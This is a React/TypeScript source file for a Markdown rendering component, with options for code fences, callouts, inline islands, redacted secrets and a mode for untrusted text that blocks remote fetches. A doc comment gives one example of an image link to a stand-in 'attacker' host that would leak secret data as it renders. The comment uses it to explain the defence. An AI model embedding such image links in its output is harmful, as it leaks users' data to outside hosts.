import { useRouterLinks } from "@graffiti/client/markdown/useRouterLinks.ts";
import type { UrlTransform } from "@graffiti/shared/markdown/markdownLinks.ts";
import { Markdown as WordsMarkdown } from "@pierre/words/react";

import "./words.css";
import "../redactedSecret.css";
import type { ReactiveIslands } from "@pierre/words/react";
import { useRef, useState } from "react";

import { codeFencePlugins, fenceLanguages } from "./codeFences.ts";
import type { CodeFence } from "./codeFences.ts";
import { CodeFences } from "./CodeFences.tsx";
import { useCodeThemes } from "./codeThemes.ts";
import { markdownCallOptions } from "./markdownDefaults.ts";
import { markdownOptions, renderedIslands } from "./markdownOptions.ts";
import { useMarkdownDefaults } from "./MarkdownProvider.tsx";
import { hideRedacted } from "./redactedMarkdown.ts";

import references from "../InlineReference.module.css";
import classes from "./prose.module.css";

/**
 * Markdown, rendered by @pierre/words in the shared prose style (`prose.module.css`). It renders
 * on the server and hydrates; links to the app's own pages navigate in place.
 *
 * Quotes starting with a GitHub alert marker (`> [!NOTE]`, `[!TIP]`, `[!IMPORTANT]`,
 * `[!WARNING]`, `[!CAUTION]`) are drawn as callouts; text after the marker is the callout's title.
 *
 * `islands` are the inline components the text can name (`:person[Name]{username="…"}`), and
 * `rewriteHref` points a link at the app's own page for it. Links to other sites open in a new tab.
 * Both default to the nearest `<MarkdownProvider>`'s; `null` renders without the provider's.
 * `remoteContent={false}` is for untrusted text: it renders without the page fetching anything,
 * so each island draws only its label, since islands are the app's components and can fetch.
 *
 * Fenced code is a `<CodeBlock>`, drawn on the server through Pierre and taken over by the
 * browser once it hydrates (`codeFences.ts`). It fetches nothing, so it runs under
 * `remoteContent={false}` too. A fence's `title="a.ts"` names it in the address when lines are
 * selected; an untitled one is named by a hash of its code. Mermaid fences are diagrams, drawn in
 * the browser by Pele and zoomable in place (`diagrams.ts`, `DiagramBlock.tsx`).
 *
 * Text from a definition, a transcript or an agent can't put markup on the page: words drops raw
 * HTML and unsafe links (`markdownOptions.ts`, tested against hostile input there).
 */
export function Markdown({
  children,
  compact = false,
  anchors = !compact,
  tables = false,
  islands,
  remoteContent = true,
  redacted = false,
  urlTransform,
  rewriteHref,
  className,
}: {
  children: string;
  /** Tighter spacing, for a description under a field or in a table cell. */
  compact?: boolean | undefined;
  /**
   * Give headings ids, the same ones `headingIds` gives the server, so a page's outline can
   * link to them, and a `#` link to themselves, shown on hover. On unless `compact`, whose
   * text sits inside a page that has headings of its own.
   */
  anchors?: boolean | undefined;
  /** Keep HTML tables, whose cells can hold Markdown blocks that GFM tables can't. */
  tables?: boolean | undefined;
  /**
   * Inline components the text can name, in Words' form (`wordsIslands`). Keep it a stable object
   * (a module constant). The provider's by default; `null` for none.
   */
  islands?: ReactiveIslands | null | undefined;
  /**
   * Whether the text may make the page fetch things: images, and links that resolve against the
   * app's own origin. Pass `false` for text an agent or anyone else could have written, where an
   * image like `![](https://attacker/?d=secret)` would leak what it says as it renders: every
   * image becomes its alt text, only absolute `http`, `https` and `mailto` links and in-page
   * anchors are kept (`withoutRemoteContent` in `markdownLinks.ts`), and each island draws only
   * its label, since islands render the app's components, which can fetch. For untrusted text with islands that
   * fetch nothing, pass `urlTransform={withoutRemoteContent}` instead.
   */
  remoteContent?: boolean | undefined;
  /**
   * For a thread's text: each secret the host removed, written as `[redacted: API token]`, is drawn
   * as `<RedactedSecret>`'s bar. Off by default, since anyone's own document may write a link's
   * label that way.
   */
  redacted?: boolean | undefined;
  /**
   * Decides each link's (`href`) and image's (`src`) URL, after `remoteContent`: the URL to use,
   * or undefined to drop it. A dropped link renders as its text, a dropped image as its alt text.
   */
  urlTransform?: UrlTransform | undefined;
  /**
   * A link's target, pointed at the app's own page for it, after `urlTransform`. The provider's
   * by default; `null` keeps links as written.
   */
  rewriteHref?: ((url: string) => string) | null | undefined;
  className?: string | undefined;
}) {
  const onClick = useRouterLinks();
  const provided = markdownCallOptions({ islands, rewriteHref }, useMarkdownDefaults());
  const host = useRef<HTMLDivElement>(null);
  const [fences] = useState(() => new Map<string, CodeFence>());
  // A string, so new text with the same languages keeps the same plugins (`codeFencePlugins`).
  const languages = fenceLanguages(children);
  const text = redacted ? hideRedacted(children) : children;
  const plugins = codeFencePlugins(
    languages,
    fences,
    useCodeThemes(),
    typeof document === "undefined" ? text : undefined,
  );
  const islandsShown = renderedIslands(provided.islands, remoteContent);
  return (
    <div
      ref={host}
      style={{ display: "contents" }}
      className={remoteContent ? references.undrawnMentions : undefined}
    >
      <WordsMarkdown
        mode="static"
        {...markdownOptions({
          compact,
          anchors,
          tables,
          remoteContent,
          redacted,
          urlTransform,
          rewriteHref: provided.rewriteHref,
        })}
        className={[classes.prose, compact && classes.compact, className].filter(Boolean).join(" ")}
        onClick={onClick}
        plugins={plugins}
        {...(islandsShown !== undefined && { islands: islandsShown })}
      >
        {text}
      </WordsMarkdown>
      <CodeFences host={host} fences={fences} />
    </div>
  );
}
